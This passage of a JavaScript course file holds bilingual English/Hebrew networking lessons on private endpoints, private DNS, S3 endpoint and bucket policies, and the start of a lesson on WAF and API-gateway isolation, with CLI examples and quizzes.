    title: T("Isolation step 5: private access to cloud services (PrivateLink, Private Endpoint, PSC)", "בידוד שלב 5: גישה פרטית לשירותי ענן (PrivateLink, Private Endpoint, PSC)"),
    tldr: T(
      "Managed services (S3, Storage accounts, SQL, Key Vault, SaaS APIs) listen on public endpoints by default. Private endpoints give them a private IP inside your VPC, private DNS makes the normal hostname resolve to it, and then you turn public network access off and add endpoint policies, so the service is unreachable from the internet and your VPC can only reach your own resources.",
      "שירותים מנוהלים (S3, Storage accounts, SQL, Key Vault, APIs של SaaS) מאזינים כברירת מחדל על endpoints ציבוריים. Private endpoints נותנים להם IP פרטי בתוך ה-VPC שלך, private DNS גורם לשם הרגיל להצביע אליו, ואז מכבים גישה ציבורית ומוסיפים endpoint policies, כך שהשירות לא נגיש מהאינטרנט וה-VPC שלך מגיע רק למשאבים שלך."
    ),
    analogy: T(
      "Your database-as-a-service is a shop on a busy public street. A private endpoint builds a private corridor from your office straight into the shop's back room, with its own door number inside your building. Private DNS changes the sign in your lobby so 'the shop' points to that corridor. Turning off public access bricks up the shop's street door. An endpoint policy is a rule on the corridor: it only leads to your own locker in that shop, not to anyone else's.",
      "ה-DB המנוהל שלך הוא חנות ברחוב ציבורי הומה. Private endpoint בונה מסדרון פרטי מהמשרד שלך ישר לחדר האחורי של החנות, עם מספר דלת משלו בתוך הבניין שלך. Private DNS מחליף את השלט בלובי כך ש'החנות' מפנה למסדרון הזה. כיבוי הגישה הציבורית סוגר בלבנים את דלת הרחוב של החנות. Endpoint policy הוא חוק על המסדרון: הוא מוביל רק ללוקר שלך בחנות, לא ללוקרים של אחרים."
    ),
    sections: [
      {
        h: T("The problem: PaaS lives on the internet", "הבעיה: PaaS חי באינטרנט"),
        body: T(
          `<p>You built isolated subnets with no internet route (step 2). Then the app needs S3, a Storage account, Azure SQL, Key Vault, ECR. By default those are <strong>public endpoints</strong> (<code>mybucket.s3.eu-west-1.amazonaws.com</code>, <code>acme.blob.core.windows.net</code>), so the usual "fix" is to add a NAT route, and now your isolated subnet can reach the whole internet.</p>
<p>And the other direction: the service itself accepts connections from anywhere on the internet, protected only by credentials. A leaked storage key works from a laptop in another country.</p>
<p>Three ways to fix it, from weakest to strongest:</p>
<table>
<tr><th>Option</th><th>How it works</th><th>Service still public?</th></tr>
<tr><td>IP firewall on the service</td><td>allow only your NAT IPs</td><td>yes, filtered by source IP</td></tr>
<tr><td>Service endpoints (Azure) / gateway endpoints (AWS S3, DynamoDB)</td><td>traffic from your subnet takes the provider backbone; the service can require "from this VNet / this endpoint"</td><td>the endpoint is still the public hostname and IP</td></tr>
<tr><td>Private endpoint / PrivateLink / PSC</td><td>a network interface with a private IP in <em>your</em> subnet, mapped to one specific resource</td><td>no, if you then disable public network access</td></tr>
</table>`,
          `<p>בנית subnets מבודדים בלי route לאינטרנט (שלב 2). ואז האפליקציה צריכה S3, Storage account, Azure SQL, Key Vault, ECR. כברירת מחדל אלה <strong>endpoints ציבוריים</strong> (<code>mybucket.s3.eu-west-1.amazonaws.com</code>, <code>acme.blob.core.windows.net</code>), אז "התיקון" הרגיל הוא להוסיף route ל-NAT, ועכשיו ה-subnet המבודד שלך מגיע לכל האינטרנט.</p>
<p>ומהכיוון השני: השירות עצמו מקבל חיבורים מכל מקום באינטרנט, ומוגן רק על ידי credentials. מפתח storage שדלף עובד מלפטופ במדינה אחרת.</p>
<p>שלוש דרכים לתקן, מהחלשה לחזקה:</p>
<table>
<tr><th>אפשרות</th><th>איך זה עובד</th><th>השירות עדיין ציבורי?</th></tr>
<tr><td>IP firewall על השירות</td><td>לאפשר רק את כתובות ה-NAT שלך</td><td>כן, עם סינון לפי IP של המקור</td></tr>
<tr><td>Service endpoints (Azure) או gateway endpoints (AWS, ל-S3 ו-DynamoDB)</td><td>התעבורה מה-subnet שלך עוברת ב-backbone של הספק; השירות יכול לדרוש "רק מה-VNet הזה" או "רק מה-endpoint הזה"</td><td>ה-endpoint הוא עדיין ה-hostname וה-IP הציבוריים</td></tr>
<tr><td>Private endpoint, PrivateLink או PSC</td><td>ממשק רשת עם IP פרטי ב-subnet <em>שלך</em>, שממופה למשאב ספציפי אחד</td><td>לא, אם אחר כך מכבים את הגישה הציבורית</td></tr>
</table>`
        )
      },
      {
        h: T("Private endpoints per cloud", "Private endpoints בכל ענן"),
        body: T(
          `<ul>
<li><strong>AWS</strong>: <em>interface VPC endpoints</em> (powered by PrivateLink) create ENIs in your subnets for services like STS, ECR, KMS, Secrets Manager, SSM, and for third-party SaaS that publish an endpoint service. Billed per endpoint per AZ per hour plus per GB. <em>Gateway endpoints</em> for S3 and DynamoDB are free and work through a route-table prefix list instead of an ENI.</li>
<li><strong>Azure</strong>: <em>Private Endpoint</em> puts a NIC with a private IP in your subnet for one specific resource and sub-resource (e.g. storage account <code>acme</code>, sub-resource <code>blob</code>). Then set the resource's <code>publicNetworkAccess</code> to <code>Disabled</code>.</li>
<li><strong>GCP</strong>: <em>Private Service Connect</em> endpoints give Google APIs or a producer's service an internal IP in your VPC; <em>Private Google Access</em> lets VMs without external IPs reach Google APIs.</li>
</ul>
<pre># AWS: interface endpoint for Secrets Manager in the app subnets
aws ec2 create-vpc-endpoint --vpc-id vpc-0prod --vpc-endpoint-type Interface \\
  --service-name com.amazonaws.eu-west-1.secretsmanager \\
  --subnet-ids subnet-0app1a subnet-0app1b --security-group-ids sg-0endpoints \\
  --private-dns-enabled

# Azure: private endpoint for blob, then close the public door
az network private-endpoint create -g rg-prod -n pe-acme-blob \\
  --vnet-name vnet-prod --subnet snet-endpoints \\
  --private-connection-resource-id $(az storage account show -n acme -g rg-prod --query id -o tsv) \\
  --group-id blob --connection-name acme-blob
az storage account update -n acme -g rg-prod --public-network-access Disabled</pre>
<p>Interface endpoints have a <strong>security group</strong> too: allow 443 only from the app SG, not from the whole VPC.</p>`,
          `<ul>
<li><strong>AWS</strong>: <em>interface VPC endpoints</em> (מבוססים על PrivateLink) יוצרים ENIs ב-subnets שלך לשירותים כמו STS, ECR, KMS, Secrets Manager, SSM, ולספקי SaaS שמפרסמים endpoint service. החיוב הוא לכל endpoint, לכל AZ, לשעה, ועוד לכל GB. <em>Gateway endpoints</em> ל-S3 ול-DynamoDB הם בחינם, ועובדים דרך prefix list ב-route table במקום דרך ENI.</li>
<li><strong>Azure</strong>: <em>Private Endpoint</em> שם NIC עם IP פרטי ב-subnet שלך, למשאב ספציפי אחד ול-sub-resource שלו (למשל storage account בשם <code>acme</code>, עם ה-sub-resource <code>blob</code>). אחר כך קובעים את <code>publicNetworkAccess</code> של המשאב ל-<code>Disabled</code>.</li>
<li><strong>GCP</strong>: endpoints של <em>Private Service Connect</em> נותנים ל-Google APIs או לשירות של ספק IP פנימי ב-VPC שלך; <em>Private Google Access</em> מאפשר ל-VMs בלי IP חיצוני להגיע ל-Google APIs.</li>
</ul>
<pre># AWS: interface endpoint for Secrets Manager in the app subnets
aws ec2 create-vpc-endpoint --vpc-id vpc-0prod --vpc-endpoint-type Interface \\
  --service-name com.amazonaws.eu-west-1.secretsmanager \\
  --subnet-ids subnet-0app1a subnet-0app1b --security-group-ids sg-0endpoints \\
  --private-dns-enabled

# Azure: private endpoint for blob, then close the public door
az network private-endpoint create -g rg-prod -n pe-acme-blob \\
  --vnet-name vnet-prod --subnet snet-endpoints \\
  --private-connection-resource-id $(az storage account show -n acme -g rg-prod --query id -o tsv) \\
  --group-id blob --connection-name acme-blob
az storage account update -n acme -g rg-prod --public-network-access Disabled</pre>
<p>גם ל-interface endpoints יש <strong>security group</strong>: לאפשר 443 רק מה-SG של האפליקציה, לא מכל ה-VPC.</p>`
        )
      },
      {
        h: T("Private DNS: the part that actually breaks", "Private DNS: החלק שבאמת נשבר"),
        body: T(
          `<p>Your code keeps using the normal hostname (<code>acme.blob.core.windows.net</code>), because TLS certificates and SDKs expect it. DNS must answer that name with the <strong>private</strong> IP inside your network and the public IP outside. Azure does it with a CNAME chain and a private DNS zone:</p>
<pre># from the internet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
acme.privatelink.blob.core.windows.net  canonical name = blob.ams07prdstr02a.store.core.windows.net
Address: 20.60.x.x                       # public IP (and access is Disabled, so 403)

# from a VM in the linked VNet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
Address: 10.30.8.5                       # private endpoint NIC</pre>
<p>That needs the private DNS zone <code>privatelink.blob.core.windows.net</code> with an A record for <code>acme</code>, <strong>linked to every VNet</strong> that resolves it (or to the hub VNet whose DNS resolver the spokes use). In AWS, <code>--private-dns-enabled</code> does the same for interface endpoints inside that VPC; other VPCs and on-prem need Route 53 Resolver endpoints and rules.</p>
<blockquote>⚠️ Production tip: the most common private-endpoint incident is DNS, not networking: a spoke VNet not linked to the zone, an on-prem DNS server that doesn't forward <code>privatelink.*</code> zones to the cloud resolver, or a developer's laptop on VPN resolving the public IP. Symptom: <code>403 AuthorizationFailure</code> or a timeout from some clients while others work. Always check <code>nslookup</code> from the failing client first.</blockquote>`,
          `<p>הקוד שלך ממשיך להשתמש ב-hostname הרגיל (<code>acme.blob.core.windows.net</code>), כי תעודות TLS ו-SDKs מצפים לו. ה-DNS חייב לענות על השם הזה עם ה-IP ה<strong>פרטי</strong> בתוך הרשת שלך, ועם ה-IP הציבורי מבחוץ. Azure עושה את זה עם שרשרת CNAME ו-private DNS zone:</p>
<pre># from the internet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
acme.privatelink.blob.core.windows.net  canonical name = blob.ams07prdstr02a.store.core.windows.net
Address: 20.60.x.x                       # public IP (and access is Disabled, so 403)

# from a VM in the linked VNet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
Address: 10.30.8.5                       # private endpoint NIC</pre>
<p>זה דורש private DNS zone בשם <code>privatelink.blob.core.windows.net</code> עם רשומת A ל-<code>acme</code>, <strong>מקושרת לכל VNet</strong> שעושה לשם resolve (או ל-VNet של ה-hub, שה-spokes משתמשים ב-DNS resolver שלו). ב-AWS, <code>--private-dns-enabled</code> עושה את אותו דבר ל-interface endpoints בתוך אותו VPC; VPC-ים אחרים ו-on-prem צריכים Route 53 Resolver endpoints וחוקים.</p>
<blockquote>⚠️ טיפ לפרודקשן: התקלה הכי נפוצה עם private endpoints היא DNS, לא רשת: VNet של spoke שלא מקושר ל-zone, שרת DNS ב-on-prem שלא מעביר את ה-zones של <code>privatelink.*</code> ל-resolver של הענן, או לפטופ של מפתח על VPN שמקבל את ה-IP הציבורי. הסימפטום: <code>403 AuthorizationFailure</code> או timeout אצל חלק מה-clients, כשאחרים עובדים. תמיד תתחיל עם <code>nslookup</code> מה-client שנכשל.</blockquote>`
        )
      },
      {
        h: T("Endpoint policies: private doesn't mean only yours", "Endpoint policies: פרטי לא אומר רק שלך"),
        body: T(
          `<p>A private path to S3 is a private path to <strong>all of S3</strong>, including an attacker's bucket. Stolen credentials inside your VPC can copy data out through your own endpoint, with no internet egress at all. Close both directions:</p>
<pre>// 1. VPC endpoint policy: this endpoint only reaches our org's buckets
{ "Statement": [{ "Effect": "Allow", "Principal": "*", "Action": "s3:*",
    "Resource": "*",
    "Condition": { "StringEquals": { "aws:ResourceOrgID": "o-a1b2c3d4e5" } } }] }

// 2. Bucket policy: this bucket is only reachable through our endpoint
{ "Statement": [{ "Effect": "Deny", "Principal": "*", "Action": "s3:*",
    "Resource": ["arn:aws:s3:::acme-prod-data", "arn:aws:s3:::acme-prod-data/*"],
    "Condition": { "StringNotEquals": { "aws:SourceVpce": "vpce-0a1b2c3d" } } }] }</pre>
<p>Together these form a <strong>data perimeter</strong>: our identities, only our resources, only from our networks. Azure's equivalents are disabling public access plus Azure Policy and, for storage, network security perimeters; GCP's is VPC Service Controls.</p>
<blockquote>⚠️ A bucket policy that denies everything not from the endpoint also blocks the AWS console and your CI runners outside the VPC. Add explicit exceptions (e.g. <code>aws:PrincipalArn</code> of a break-glass role) before you apply it, or you will lock out yourself.</blockquote>`,
          `<p>מסלול פרטי ל-S3 הוא מסלול פרטי ל-<strong>כל S3</strong>, כולל ל-bucket של תוקף. Credentials גנובים בתוך ה-VPC שלך יכולים להעתיק data החוצה דרך ה-endpoint שלך, בלי שום egress לאינטרנט. סוגרים את שני הכיוונים:</p>
<pre>// 1. VPC endpoint policy: this endpoint only reaches our org's buckets
{ "Statement": [{ "Effect": "Allow", "Principal": "*", "Action": "s3:*",
    "Resource": "*",
    "Condition": { "StringEquals": { "aws:ResourceOrgID": "o-a1b2c3d4e5" } } }] }

// 2. Bucket policy: this bucket is only reachable through our endpoint
{ "Statement": [{ "Effect": "Deny", "Principal": "*", "Action": "s3:*",
    "Resource": ["arn:aws:s3:::acme-prod-data", "arn:aws:s3:::acme-prod-data/*"],
    "Condition": { "StringNotEquals": { "aws:SourceVpce": "vpce-0a1b2c3d" } } }] }</pre>
<p>ביחד הם יוצרים <strong>data perimeter</strong>: רק הזהויות שלנו, רק למשאבים שלנו, רק מהרשתות שלנו. המקבילות ב-Azure הן כיבוי גישה ציבורית יחד עם Azure Policy, וב-storage גם network security perimeters; ב-GCP זה VPC Service Controls.</p>
<blockquote>⚠️ Bucket policy שחוסם כל מה שלא מגיע מה-endpoint חוסם גם את ה-console של AWS ואת ה-CI runners שלך שמחוץ ל-VPC. תוסיף חריגים מפורשים (למשל <code>aws:PrincipalArn</code> של role ל-break-glass) לפני שאתה מחיל אותו, אחרת תנעל את עצמך בחוץ.</blockquote>`
        )
      },
      {
        h: T("Prove it: private inside, dead outside", "להוכיח שזה עובד: פרטי מבפנים, מת מבחוץ"),
        body: T(
          `<p>Four checks, two that must succeed and two that must fail:</p>
<pre># 1. inside the VNet/VPC: the name resolves to a PRIVATE IP          MUST SUCCEED
$ dig +short acme.blob.core.windows.net
acme.privatelink.blob.core.windows.net.
10.30.8.5

# 2. inside: the request works over the private path                  MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code} %{remote_ip}\\n' \\
    "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
200 10.30.8.5

# 3. from the internet (your laptop, off VPN): public door is closed  MUST FAIL
$ curl -s -o /dev/null -w '%{http_code}\\n' "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
403                                  # AuthorizationFailure: public network access disabled

# 4. AWS: through our endpoint to a bucket outside our org             MUST FAIL
$ aws s3 cp s3://some-other-account-bucket/x.txt -
An error occurred (AccessDenied) ... with an explicit deny in a VPC endpoint policy</pre>
<p>Check 1 proves DNS, 2 the private path, 3 the closed public door, 4 the endpoint policy. If check 2 shows a <em>public</em> <code>remote_ip</code>, the traffic isn't using the endpoint at all, so fix DNS before anything else.</p>`,
          `<p>ארבע בדיקות, שתיים שחייבות להצליח ושתיים שחייבות להיכשל:</p>
<pre># 1. inside the VNet/VPC: the name resolves to a PRIVATE IP          MUST SUCCEED
$ dig +short acme.blob.core.windows.net
acme.privatelink.blob.core.windows.net.
10.30.8.5

# 2. inside: the request works over the private path                  MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code} %{remote_ip}\\n' \\
    "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
200 10.30.8.5

# 3. from the internet (your laptop, off VPN): public door is closed  MUST FAIL
$ curl -s -o /dev/null -w '%{http_code}\\n' "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
403                                  # AuthorizationFailure: public network access disabled

# 4. AWS: through our endpoint to a bucket outside our org             MUST FAIL
$ aws s3 cp s3://some-other-account-bucket/x.txt -
An error occurred (AccessDenied) ... with an explicit deny in a VPC endpoint policy</pre>
<p>בדיקה 1 מוכיחה את ה-DNS, 2 את המסלול הפרטי, 3 את הדלת הציבורית הסגורה, ו-4 את ה-endpoint policy. אם בבדיקה 2 ה-<code>remote_ip</code> הוא <em>ציבורי</em>, התעבורה בכלל לא עוברת דרך ה-endpoint, אז קודם מתקנים את ה-DNS.</p>`
        )
      }
    ],
    diagram: `  VNet/VPC (no internet route)
  [app pod] --dns--> private zone privatelink.blob.core.windows.net
      |                 acme -> 10.30.8.5
      +--443--> [PE NIC 10.30.8.5] ==== provider backbone ====> [storage acct acme]
                                                                  publicNetworkAccess=Disabled
  laptop on internet --443--> acme.blob.core.windows.net (public IP) --> 403
  AWS: app -> vpce (policy: aws:ResourceOrgID = ours) -> S3; bucket policy: only aws:SourceVpce`,
    handsOn: [
      { cmd: "dig +short <account>.blob.core.windows.net   # or <service>.<region>.amazonaws.com", what: T("Run inside and outside the network. Inside must return a private IP via the privatelink CNAME; outside returns the public one.", "להריץ מבפנים ומבחוץ לרשת. מבפנים חייב לחזור IP פרטי דרך ה-CNAME של privatelink; מבחוץ חוזר ה-IP הציבורי.") },
      { cmd: "aws ec2 describe-vpc-endpoints --query 'VpcEndpoints[].[ServiceName,VpcEndpointType,PrivateDnsEnabled,State]' --output table", what: T("Inventory endpoints. Interface endpoints with PrivateDnsEnabled=false usually mean clients still use the public path.", "מלאי של endpoints. Interface endpoints עם PrivateDnsEnabled=false בדרך כלל אומרים שה-clients עדיין עוברים במסלול הציבורי.") },
      { cmd: "az storage account show -n acme -g rg-prod --query '{public:publicNetworkAccess,default:networkRuleSet.defaultAction}'", what: T("Check that the public door is closed: publicNetworkAccess Disabled (or at least defaultAction Deny).", "לבדוק שהדלת הציבורית סגורה: publicNetworkAccess במצב Disabled (או לפחות defaultAction במצב Deny).") },
      { cmd: "curl -s -o /dev/null -w '%{http_code} %{remote_ip}\\n' https://<service-host>/", what: T("The remote_ip tells you which path you really took: private endpoint IP or public IP.", "ה-remote_ip אומר לך באיזה מסלול באמת עברת: ה-IP של ה-private endpoint או IP ציבורי.") }
    ],
    mnemonic: T(
      "\"Endpoint, DNS, door, policy\": create the private endpoint, make DNS point to it, close the public door, and limit the endpoint to your own resources.",
      "\"Endpoint, DNS, דלת, policy\": יוצרים private endpoint, גורמים ל-DNS להצביע אליו, סוגרים את הדלת הציבורית, ומגבילים את ה-endpoint למשאבים שלך."
    ),
    pitfalls: [
      T("Creating a private endpoint but leaving public network access enabled. The service is still reachable from the internet with a leaked key.", "ליצור private endpoint ולהשאיר את הגישה הציבורית פתוחה. השירות עדיין נגיש מהאינטרנט עם מפתח שדלף."),
      T("Forgetting to link the privatelink DNS zone to every VNet (or forwarding from on-prem): some clients resolve the public IP and fail with 403 or timeouts.", "לשכוח לקשר את ה-DNS zone של privatelink לכל VNet (או את ה-forwarding מ-on-prem): חלק מה-clients מקבלים את ה-IP הציבורי ונכשלים עם 403 או timeouts."),
      T("No endpoint policy: the private path to S3 or Storage reaches any account's resources, which makes exfiltration through your own endpoint easy.", "בלי endpoint policy: המסלול הפרטי ל-S3 או ל-Storage מגיע למשאבים של כל account, וזה הופך הוצאת data דרך ה-endpoint שלך לקלה."),
      T("Thinking Azure service endpoints make the service private. The resource still has a public IP; only the source is restricted.", "לחשוב ש-service endpoints של Azure הופכים את השירות לפרטי. למשאב עדיין יש IP ציבורי; רק המקור מוגבל.")
    ],
    interview: [
      {
        q: T("Service endpoint vs private endpoint in Azure?", "Service endpoint מול private endpoint ב-Azure?"),
        a: T("A service endpoint keeps the service's public endpoint but routes your subnet's traffic over the backbone and lets the resource firewall allow that subnet. A private endpoint gives one specific resource a private IP in your VNet, works from peered VNets and on-prem, and lets you disable public access completely. For real isolation use private endpoints plus private DNS zones.", "Service endpoint משאיר את ה-endpoint הציבורי של השירות, אבל מנתב את התעבורה מה-subnet שלך דרך ה-backbone ומאפשר ל-firewall של המשאב להרשות את ה-subnet הזה. Private endpoint נותן למשאב ספציפי אחד IP פרטי ב-VNet שלך, עובד מ-VNets מחוברים ב-peering ומ-on-prem, ומאפשר לכבות גישה ציבורית לגמרי. לבידוד אמיתי משתמשים ב-private endpoints יחד עם private DNS zones.")
      },
      {
        q: T("Your pods in an isolated subnet need S3 and ECR. How without NAT?", "ה-Pod-ים שלך ב-subnet מבודד צריכים S3 ו-ECR. איך בלי NAT?"),
        a: T("S3 gateway endpoint (free, route table prefix list) with an endpoint policy restricted to our org or specific buckets; interface endpoints for ecr.api, ecr.dkr and STS (for IRSA/Pod Identity) with private DNS on and an SG allowing 443 from the node SG. ECR image layers come from S3, so the gateway endpoint is required too. Then verify with curl that remote_ip is private and that the data subnet has no 0.0.0.0/0 route.", "Gateway endpoint ל-S3 (בחינם, דרך prefix list ב-route table) עם endpoint policy שמוגבל ל-org שלנו או ל-buckets ספציפיים; interface endpoints ל-ecr.api, ל-ecr.dkr ול-STS (בשביל IRSA או Pod Identity), עם private DNS דלוק ו-SG שמרשה 443 מה-SG של ה-nodes. השכבות של ה-images ב-ECR מגיעות מ-S3, אז גם ה-gateway endpoint הכרחי. אחר כך מאמתים עם curl שה-remote_ip פרטי ושאין ל-subnet route ל-0.0.0.0/0.")
      }
    ],
    quiz: [
      {
        q: T("After creating an Azure private endpoint, VMs in a peered spoke VNet still get the public IP for the storage account. Why?", "אחרי שיצרת private endpoint ב-Azure, VMs ב-VNet של spoke שמחובר ב-peering עדיין מקבלים את ה-IP הציבורי של ה-storage account. למה?"),
        options: [T("Private endpoints don't work across peering", "Private endpoints לא עובדים דרך peering"), T("The privatelink private DNS zone isn't linked to the spoke VNet (or its DNS resolver)", "ה-private DNS zone של privatelink לא מקושר ל-VNet של ה-spoke (או ל-DNS resolver שלו)"), T("The storage account needs a restart", "צריך לעשות restart ל-storage account"), T("NSGs block DNS", "NSGs חוסמים DNS")],
        answer: 1,
        explain: T("Routing works over peering; DNS is the missing piece. Link the zone to the spoke or point the spoke at a hub resolver that has it.", "ה-routing עובד דרך peering; ה-DNS הוא החלק החסר. מקשרים את ה-zone ל-spoke, או מכוונים את ה-spoke ל-resolver ב-hub שיש לו את ה-zone.")
      },
      {
        q: T("Why add an endpoint policy to an S3 VPC endpoint?", "למה להוסיף endpoint policy ל-VPC endpoint של S3?"),
        options: [T("To make it faster", "כדי שיהיה מהיר יותר"), T("So the private path only reaches your own buckets, blocking exfiltration to other accounts", "כדי שהמסלול הפרטי יגיע רק ל-buckets שלך, ויחסום הוצאת data ל-accounts אחרים"), T("It's required for the endpoint to work", "זה הכרחי כדי שה-endpoint יעבוד"), T("To enable encryption", "כדי להפעיל הצפנה")],
        answer: 1,
        explain: T("Without it, the endpoint allows access to any bucket, including one an attacker owns.", "בלעדיו, ה-endpoint מאפשר גישה לכל bucket, כולל אחד שבבעלות התוקף.")
      },
      {
        q: T("Inside the VPC, curl to the service shows remote_ip 52.x.x.x. What does it mean?", "בתוך ה-VPC, curl לשירות מראה remote_ip בכתובת 52.x.x.x. מה זה אומר?"),
        options: [T("The private endpoint works", "ה-private endpoint עובד"), T("Traffic isn't using the private endpoint: DNS still resolves the public IP", "התעבורה לא עוברת דרך ה-private endpoint: ה-DNS עדיין מחזיר את ה-IP הציבורי"), T("It's the NAT gateway's IP", "זה ה-IP של ה-NAT gateway"), T("The endpoint has a public IP by design", "ל-endpoint יש IP ציבורי מעצם התכנון")],
        answer: 1,
        explain: T("A private endpoint answers on a private IP in your subnet. A public remote_ip means the client resolved and used the public endpoint.", "Private endpoint עונה על IP פרטי ב-subnet שלך. remote_ip ציבורי אומר שה-client קיבל מה-DNS את ה-endpoint הציבורי והשתמש בו.")
      }
    ],
    related: ["iso-2-l3-subnets-routing", "iso-7-egress", "net-dns", "net-vpc", "pr-network-isolation-deep"]
  });

  // ------------------------------------------------------------------ iso-6: L7 and identity
  INFRA.lessons.push({
    id: "iso-6-l7-and-identity",
    track: "networking",
    order: 146,
    icon: "🪪",
    level: 3,
    minutes: 16,
    title: T("Isolation step 6: L7 and identity (WAF, gateways, mTLS, mesh policy, zero trust)", "בידוד שלב 6: L7 וזהות (WAF, gateways, mTLS, policy ב-mesh, zero trust)"),
    tldr: T(
      "Below L7, isolation knows IPs and ports. At L7 it knows who is calling (a workload identity from an mTLS certificate, or a user from SSO) and what they ask for (method, path). Use a WAF and API gateway at the edge, mTLS with STRICT mode inside, AuthorizationPolicy per service on SPIFFE identities, and identity-aware proxies instead of VPNs for humans.",
      "מתחת ל-L7, הבידוד מכיר כתובות IP ו-ports. ב-L7 הוא יודע מי קורא (זהות של workload מתעודת mTLS, או משתמש מ-SSO) ומה הוא מבקש (method, path). משתמשים ב-WAF וב-API gateway בקצה, ב-mTLS במצב STRICT בפנים, ב-AuthorizationPolicy לכל שירות על זהויות SPIFFE, וב-identity-aware proxies במקום VPN לבני אדם."
    ),
    analogy: T(
      "L3/L4 isolation is a building where your key card opens floor 4. L7 and identity is the receptionist on floor 4 who checks your name against today's meeting list and lets you into room 412 only, only to read, not to move furniture. And mTLS means both of you show ID: you check that the receptionist really works there, and she checks you.",
      "בידוד ב-L3/L4 הוא בניין שבו כרטיס הכניסה שלך פותח את קומה 4. L7 וזהות זו פקידת הקבלה בקומה 4, שבודקת את השם שלך מול רשימת הפגישות של היום ומכניסה אותך רק לחדר 412, ורק לקרוא, לא להזיז רהיטים. ו-mTLS אומר ששניכם מציגים תעודה: אתה בודק שהיא באמת עובדת שם, והיא בודקת אותך."
    ),
    sections: [
      {
        h: T("Why IPs are not enough", "למה כתובות IP לא מספיקות"),
        body: T(
          `<p>Everything in steps 1 to 4 decides on addresses. That breaks down in three ways:</p>
<ul>
<li><strong>Shared sources</strong>: 30 services run behind one node IP or one NAT IP. "Allow 10.20.16.0/20" allows all 30, including the one that got compromised.</li>
<li><strong>Same port, different danger</strong>: <code>GET /v1/balances</code> and <code>POST /v1/transfers</code> are both TCP 8080. L4 can't tell them apart.</li>
<li><strong>Trusted network, untrusted request</strong>: an SSRF bug makes your own frontend send requests on the attacker's behalf, from an allowed IP.</li>
</ul>
<p>L7 isolation answers two questions per request: <strong>who are you</strong> (authentication: a certificate, a token) and <strong>may you do this</strong> (authorization: policy on identity + method + path). This is the core of <strong>zero trust</strong> (NIST SP 800-207): network location grants nothing by itself, every request is authenticated and authorized. You keep the network walls from steps 1 to 5; zero trust adds a check that doesn't care where the packet came from.</p>`,
          `<p>כל מה שבשלבים 1 עד 4 מחליט לפי כתובות. זה נשבר בשלוש דרכים:</p>
<ul>
<li><strong>מקורות משותפים</strong>: 30 שירותים רצים מאחורי IP אחד של node או IP אחד של NAT. "לאפשר 10.20.16.0/20" מאפשר את כל ה-30, כולל זה שנפרץ.</li>
<li><strong>אותו port, סכנה שונה</strong>: <code>GET /v1/balances</code> ו-<code>POST /v1/transfers</code> שניהם TCP 8080. L4 לא יודע להבדיל ביניהם.</li>
<li><strong>רשת מהימנה, בקשה לא מהימנה</strong>: באג SSRF גורם ל-frontend שלך לשלוח בקשות בשם התוקף, מכתובת IP מותרת.</li>
</ul>
<p>בידוד ב-L7 עונה על שתי שאלות לכל בקשה: <strong>מי אתה</strong> (authentication: תעודה, טוקן) ו<strong>האם מותר לך לעשות את זה</strong> (authorization: policy לפי זהות, method ו-path). זה הלב של <strong>zero trust</strong> (NIST SP 800-207): מיקום ברשת לא נותן כלום בפני עצמו, וכל בקשה עוברת אימות והרשאה. את קירות הרשת משלבים 1 עד 5 משאירים; zero trust מוסיף בדיקה שלא אכפת לה מאיפה ה-packet הגיע.</p>`
        )
      },
      {
        h: T("At the edge: WAF and API gateway", "בקצה: WAF ו-API gateway"),
        body: T(
          `<p>North-south traffic (from users) gets two L7 filters before it reaches any service:</p>
<ul>
<li><strong>WAF</strong> (AWS WAF, Azure WAF on Front Door / Application Gateway, Cloud Armor, Cloudflare): managed rule sets for OWASP-style attacks (SQL injection, XSS, known bad inputs), rate-based rules, geo and IP reputation. It blocks <em>bad requests</em>, it doesn't know your business rules.</li>
<li><strong>API gateway</strong> (Kong, Envoy Gateway, AWS API Gateway, Apigee): authenticates the caller (JWT/OIDC, API keys, mTLS for partners), enforces per-route scopes and quotas, and is the <strong>only</strong> public entry to internal APIs. Internal services are never exposed directly.</li>
</ul>
<pre># AWS WAF rule (excerpt): rate limit login to 100 requests / 5 min per IP
{ "Name": "login-rate", "Priority": 10,
  "Statement": { "RateBasedStatement": { "Limit": 100, "EvaluationWindowSec": 300,
    "AggregateKeyType": "IP",
    "ScopeDownStatement": { "ByteMatchStatement": {
      "FieldToMatch": { "UriPath": {} }, "PositionalConstraint": "STARTS_WITH",
      "SearchString": "/api/login",
      "TextTransformations": [{ "Priority": 0, "Type": "NONE" }] } } } },
  "Action": { "Block": {} },
  "VisibilityConfig": { "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true, "MetricName": "login-rate" } }</pre>
<blockquote>⚠️ Production tip: start every new WAF rule in <strong>Count</strong> mode for a few days and look at what it would have blocked. Managed rules flag real traffic surprisingly often (large JSON bodies, base64 uploads), and a WAF that blocks your checkout is an outage you caused yourself.</blockquote>`,
          `<p>תעבורת north-south (ממשתמשים) עוברת שני מסננים של L7 לפני שהיא מגיעה לשירות כלשהו:</p>
<ul>
<li><strong>WAF</strong> (AWS WAF, Azure WAF על Front Door או Application Gateway, Cloud Armor, Cloudflare): סטים מנוהלים של חוקים נגד התקפות בסגנון OWASP (SQL injection, XSS, קלטים זדוניים מוכרים), חוקי rate, ו-reputation לפי מדינה ו-IP. הוא חוסם <em>בקשות רעות</em>, הוא לא מכיר את חוקי העסק שלך.</li>
<li><strong>API gateway</strong> (Kong, Envoy Gateway, AWS API Gateway, Apigee): מאמת את ה-caller (JWT/OIDC, API keys, mTLS לשותפים), אוכף scopes ו-quotas לכל route, והוא הכניסה הציבורית <strong>היחידה</strong> ל-APIs פנימיים. שירותים פנימיים אף פעם לא חשופים ישירות.</li>
</ul>
<pre># AWS WAF rule (excerpt): rate limit login to 100 requests / 5 min per IP
{ "Name": "login-rate", "Priority": 10,
